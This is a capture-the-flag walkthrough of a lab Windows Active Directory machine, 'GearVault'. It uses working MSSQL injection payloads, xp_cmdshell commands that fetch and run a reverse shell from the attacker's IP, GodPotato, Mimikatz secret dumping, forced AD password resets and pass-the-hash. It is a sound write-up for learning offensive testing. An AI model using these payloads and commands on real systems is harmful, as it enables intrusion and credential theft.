+++
title = "GearVault - Walkthrough"
date = "2026-11-21"
author = "nvru"
description = "Walkthrough for the GearVault machine (Medium Windows / Active Directory)."
tags = [
  "ctf",
  "walkthrough",
  "windows",
  "active-directory",
  "iis",
  "mssql",
  "sql-injection",
  "xp-cmdshell",
  "godpotato",
  "bloodhound",
  "mimikatz",
  "privilege-escalation",
  "medium"
]
draft = false
+++

## Overview

- **Attacker IP:** `192.168.211.2`
- **Domain Controller:** `10.0.0.4`
- **Web Server:** `10.0.0.5`
- **Difficulty:** `Medium`
- **OS:** Windows / Active Directory
- **Creator:** [Marc W.](https://www.linkedin.com/in/marc-w-5346a3267/)

The objective was to enumerate the GearVault domain, gain initial access through a SQL injection in the shop web application, escalate to `NT AUTHORITY\SYSTEM` on the web server using `SeImpersonatePrivilege`, recover domain credentials, and pivot to the Domain Controller through Active Directory permission abuse and a backup operator account.

---

## Port Scanning

### Domain Controller

```text
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  ncacn_http
636/tcp   open  tcpwrapped
3268/tcp  open  ldap
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server
5985/tcp  open  http
9389/tcp  open  mc-nmf
49664/tcp open  msrpc
49666/tcp open  msrpc
49671/tcp open  msrpc
49674/tcp open  msrpc
49675/tcp open  msrpc
49676/tcp open  ncacn_http
49699/tcp open  msrpc
49711/tcp open  msrpc
49714/tcp open  msrpc
```

The Domain Controller exposed the expected Active Directory services:

- **53** - DNS
- **88 / 464** - Kerberos
- **135 / 593 / 49664-49714** - RPC
- **139** - NetBIOS
- **389 / 636** - LDAP / LDAPS
- **445** - SMB
- **3268 / 3269** - Global Catalog
- **3389** - RDP
- **5985** - WinRM
- **9389** - AD Web Services

---

### Web Server

```text
PORT     STATE SERVICE
80/tcp   open  http
3389/tcp open  ms-wbt-server
```

The web server exposed only:

- **80** - HTTP
- **3389** - RDP

---

## Enumeration

### Web Server HTTP Enumeration

Visiting port **80** redirected to `www.gearvault.local`.

![Redirect](/images/hsm/gearvault/01.png)

I added the hostname to `/etc/hosts`.

![Hosts entry](/images/hsm/gearvault/02.png)

The site then loaded successfully.

![Main website](/images/hsm/gearvault/03.png)

Manual enumeration revealed a subdomain:

```text
shop.gearvault.local
```

![Shop subdomain](/images/hsm/gearvault/04.png)

The site also disclosed team names.

![Team names](/images/hsm/gearvault/05.png)

The careers page explained how their infrastructure worked:

> Our shop and warehouse run on a Windows-based environment - from the point-of-sale tills to the online store on IIS and our SQL Server stock database. Our small IT team keeps it all humming, so a feel for Windows Server, Active Directory and a bit of PowerShell goes a long way in our technical roles.

![Careers page](/images/hsm/gearvault/06.png)

The page also revealed the website administrator and the names of the managing directors.

![Names](/images/hsm/gearvault/07.png)

---

### Shop Subdomain

The shop subdomain loaded correctly.

![Shop page](/images/hsm/gearvault/08.png)

The search field reflected whatever I typed, so I tested it for SQL injection.

![Search reflection](/images/hsm/gearvault/09.png)

Breaking out of the query produced a detailed SQL error, which also leaked the web root path:

```text
Source File: c:\inetpub\wwwroot\Default.aspx
Line: 43

SqlException (0x80131904): Incorrect syntax near 'os'.
```

![SQL error](/images/hsm/gearvault/10.png)

The injection was confirmed with a time-based payload:

```sql
search=1%';WAITFOR DELAY '0:0:5'--
```

The query required six columns, with the second column being the visible one. The active database user was `db_owner`, which meant it might be possible to escalate to `sysadmin` using the trusted database technique documented in HackTricks.

Reference:

- https://hacktricks.wiki/en/network-services-pentesting/pentesting-mssql-microsoft-sql-server/index.html#mssql-privilege-escalation

![db_owner](/images/hsm/gearvault/11.png)

Database version:

```sql
' UNION SELECT 1, @@version, '3',4,5,'6' -- -
```

![Database version](/images/hsm/gearvault/12.png)

Database name:

```sql
' UNION SELECT 1, DB_NAME(), '3',4,5,'6' -- -
```

```text
GearVaultShop
```

![Database name](/images/hsm/gearvault/13.png)

Checking trustworthy databases:

```sql
' UNION SELECT 1, name, CAST(b.is_trustworthy_on AS NVARCHAR(10)), 4,5,'6'
FROM master..sysdatabases AS a
INNER JOIN sys.databases AS b ON a.name = b.name -- -
```

Database roles:

```sql
' UNION SELECT 1, STRING_AGG(CONCAT(rp.name, ' -> ', mp.name), ', ')
COLLATE DATABASE_DEFAULT, '3',4,5,'6'
FROM GearVaultShop.sys.database_role_members drm
JOIN GearVaultShop.sys.database_principals rp ON drm.role_principal_id = rp.principal_id
JOIN GearVaultShop.sys.database_principals mp ON drm.member_principal_id = mp.principal_id -- -
```

![Database roles](/images/hsm/gearvault/14.png)

---

## Initial Access

### db_owner → sysadmin

I created a stored procedure that would add the `shop_svc` user to the `sysadmin` server role:

```sql
1;EXEC('CREATE OR ALTER PROCEDURE dbo.sp_elevate_me
WITH EXECUTE AS OWNER
AS
EXEC master.dbo.sp_addsrvrolemember ''shop_svc'', ''sysadmin'';');
```

The first attempts returned errors, so I sent the request through the product page instead.

![Product page](/images/hsm/gearvault/15.png)

The procedure was created without errors.

![Stored procedure created](/images/hsm/gearvault/16.png)

I executed the stored procedure.

![Execute stored procedure](/images/hsm/gearvault/17.png)

Confirmation:

```sql
1;SELECT is_srvrolemember('sysadmin')
```

And from the default injection point:

```sql
' UNION SELECT 1, CAST(IS_SRVROLEMEMBER('sysadmin') AS VARCHAR(10)), '3',4,5,'6' -- -
```

![sysadmin check](/images/hsm/gearvault/18.png)

![sysadmin confirmed](/images/hsm/gearvault/19.png)

---

### Command Execution Through xp_cmdshell

Next I enabled `xp_cmdshell`:

```sql
1;EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
```

![Enable xp_cmdshell](/images/hsm/gearvault/20.png)

Confirmed with:

```sql
' UNION SELECT
1,
CASE
WHEN EXISTS (
SELECT 1
FROM sys.configurations
WHERE name = 'xp_cmdshell'
AND value_in_use = 1
)
THEN 'Enabled'
ELSE 'Disabled'
END,
'3', 4, 5, '6' -- -
```

![xp_cmdshell enabled](/images/hsm/gearvault/21.png)

I hosted a PowerShell reverse shell on my web server and used `xp_cmdshell` to download and execute it:

```sql
1; EXEC xp_cmdshell 'powershell -c "Invoke-WebRequest -Uri http://192.168.211.2/shell.ps1 | IEX"';
```

This returned a shell as `mssqlserver` on the web server.

![Shell as mssqlserver](/images/hsm/gearvault/22.png)

---

## Privilege Escalation

### Web Server: mssqlserver → SYSTEM

Enumerating user directories did not reveal anything useful.

![User directories](/images/hsm/gearvault/23.png)

However, the `mssqlserver` account had `SeImpersonatePrivilege` enabled, which allowed escalation to `NT AUTHORITY\SYSTEM` with GodPotato.

![SeImpersonatePrivilege](/images/hsm/gearvault/24.png)

Reference:

- https://github.com/BeichenDream/GodPotato

Before escalating, I uploaded SharpHound through Penelope and collected Active Directory data:

```powershell
./SharpHound.exe -c all
```

![SharpHound](/images/hsm/gearvault/25.png)

BloodHound showed that `b.brown` had an active session on the web server, making credential extraction from memory a possibility once I had SYSTEM privileges.

![BloodHound session](/images/hsm/gearvault/26.png)

I added the web server hostname to `/etc/hosts`:

```text
shop-web01.gearvault.local
```

I verified the privilege with GodPotato:

```powershell
./GodPotato-NET4.exe -cmd "cmd /c whoami"
```

![GodPotato whoami](/images/hsm/gearvault/27.png)

Then I used it to launch a reverse shell as `NT AUTHORITY\SYSTEM`.

![SYSTEM shell](/images/hsm/gearvault/28.png)

The user flag was stored on the Administrator desktop:

```powershell
type C:\Users\Administrator\Desktop\user.txt
```

![User flag](/images/hsm/gearvault/29.png)

---

### Credential Recovery

With SYSTEM privileges, I uploaded Mimikatz and dumped LSA secrets:

```powershell
./mimikatz.exe "privilege::debug" "lsadump::secrets" "exit"
```

![Mimikatz](/images/hsm/gearvault/30.png)

One of the recovered secrets was:

```text
M$MachineBoundCertificate
```

![Recovered secret](/images/hsm/gearvault/31.png)

I also checked the Winlogon registry key:

```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

It showed auto-logon configured for `b.brown` in the `GEARVAULT` domain.

---

## Domain Controller

### SMB Enumeration

I identified the Domain Controller with NetExec:

```bash
nxc smb 10.0.0.4
```

![NetExec DC](/images/hsm/gearvault/32.png)

The machine was:

```text
DC01.gearvault.local
```

I added it to `/etc/hosts` and checked the shares available to `b.brown` using the recovered password:

```bash
nxc smb DC01.gearvault.local -u b.brown -p 'BrowN!!!2026' --shares
```

![Shares](/images/hsm/gearvault/33.png)

---

### b.brown → m.kelly

Because the IT Help Desk group had `GenericAll` over `m.kelly`, I changed her password with bloodyAD:

```bash
bloodyAD --host DC01.gearvault.local -d gearvault.local \
  -u 'b.brown' -p 'BrowN!!!2026' \
  set password 'm.kelly' 'Password123!'
```

![Reset m.kelly password](/images/hsm/gearvault/34.png)

Then I connected over WinRM:

```bash
evil-winrm-py -i DC01.gearvault.local -u m.kelly -p 'Password123!'
```

![WinRM as m.kelly](/images/hsm/gearvault/35.png)

![m.kelly shell](/images/hsm/gearvault/36.png)

---

### m.kelly → c.sanches

I knew administrators logged directly into the Domain Controller and kept tools, scripts, and scheduled maintenance jobs in `C:\IT`, but `m.kelly` had no read access to that directory.

![C:\IT access denied](/images/hsm/gearvault/37.png)

BloodHound showed that `c.sanches` was a member of the IT admins group, making that account the next target.

![c.sanches in IT admins](/images/hsm/gearvault/38.png)

`c.sanches` was not a member of Remote Management Users, so WinRM would not work. I reset the password and used RunasCs to run commands in that user's context instead.

![RunasCs note](/images/hsm/gearvault/39.png)

```bash
bloodyAD --host DC01.gearvault.local -d gearvault.local \
  -u 'b.brown' -p 'BrowN!!!2026' \
  set password 'c.sanches' 'Password123!'
```

![Reset c.sanches password](/images/hsm/gearvault/40.png)

```powershell
./RunasCs.exe c.sanches Password123! cmd.exe -r 192.168.211.2:2491 -l 2
```

![RunasCs](/images/hsm/gearvault/41.png)

![Shell as c.sanches](/images/hsm/gearvault/42.png)

---

### C:\IT Recruitment

Inside `C:\IT` I found three directories:

```text
Logs
Scripts
Tools
```

![C:\IT directories](/images/hsm/gearvault/43.png)

Recursively listing them showed a backup script:

```powershell
Get-ChildItem -Recurse
```

![C:\IT recursive listing](/images/hsm/gearvault/44.png)

`Backup-SystemSTate.ps1` contained credentials for `svc-backup`:

```text
Backup#Svc2026
```

![Backup script credentials](/images/hsm/gearvault/45.png)

The account was disabled:

```bash
nxc smb DC01.gearvault.local -u svc-backup -p 'Backup#Svc2026' --shares
```

![svc-backup disabled](/images/hsm/gearvault/46.png)

BloodHound confirmed the same.

![BloodHound disabled account](/images/hsm/gearvault/47.png)

In `C:\IT\Tools` there was a helper named `Unlock-Account.exe`.

```powershell
PS C:\IT> dir

    Directory: C:\IT

Mode          LastWriteTime         Length Name
----          -------------         ------ ----
d-----  10/18/2026  9:02 AM                Logs
d-----  10/9/2026   4:22 PM                Scripts
d-----  10/17/2026  1:20 PM                Tools

PS C:\IT> cd Tools
PS C:\IT\Tools> dir

    Directory: C:\IT\Tools

Mode          LastWriteTime         Length Name
----          -------------         ------ ----
-a----  10/7/2026   7:02 PM          32256 ntrights.exe
-a----  10/17/2026  1:20 PM           5120 Unlock-Account.exe

PS C:\IT\Tools> ./Unlock-Account.exe svc-backup
enabled + unlocked: svc-backup
```

![Unlock account](/images/hsm/gearvault/48.png)

NetExec now authenticated successfully.

![svc-backup works](/images/hsm/gearvault/49.png)

---

### Domain Controller Administrator Access

The `svc-backup` account had backup privileges, so I used the NetExec `backup_operator` module to dump the Domain Controller secrets:

```bash
nxc smb DC01.gearvault.local -u 'svc-backup' -p 'Backup#Svc2026' \
  --smb-timeout 30 -M backup_operator
```

![backup_operator module](/images/hsm/gearvault/50.png)

This returned the Administrator hash:

```text
dd8b98b5c8b8465dcee4360c9581aca9
```

I authenticated with the hash using evil-winrm-py:

```bash
evil-winrm-py -i DC01.gearvault.local -u Administrator -H 'dd8b98b5c8b8465dcee4360c9581aca9'
```

![Administrator shell](/images/hsm/gearvault/51.png)

![Privileges](/images/hsm/gearvault/53.png)

![Final shell](/images/hsm/gearvault/54.png)

---

## Credentials

```text
shop_svc:sysadmin via db_owner escalation
b.brown:BrowN!!!2026
m.kelly:Password123!
c.sanches:Password123!
svc-backup:Backup#Svc2026
Administrator:dd8b98b5c8b8465dcee4360c9581aca9
```

---

## Flags

```text
user:FLAG[sqli_t0_rce_0n_web01]
root:FLAG[SeBackupPrivilege_ftw]
```
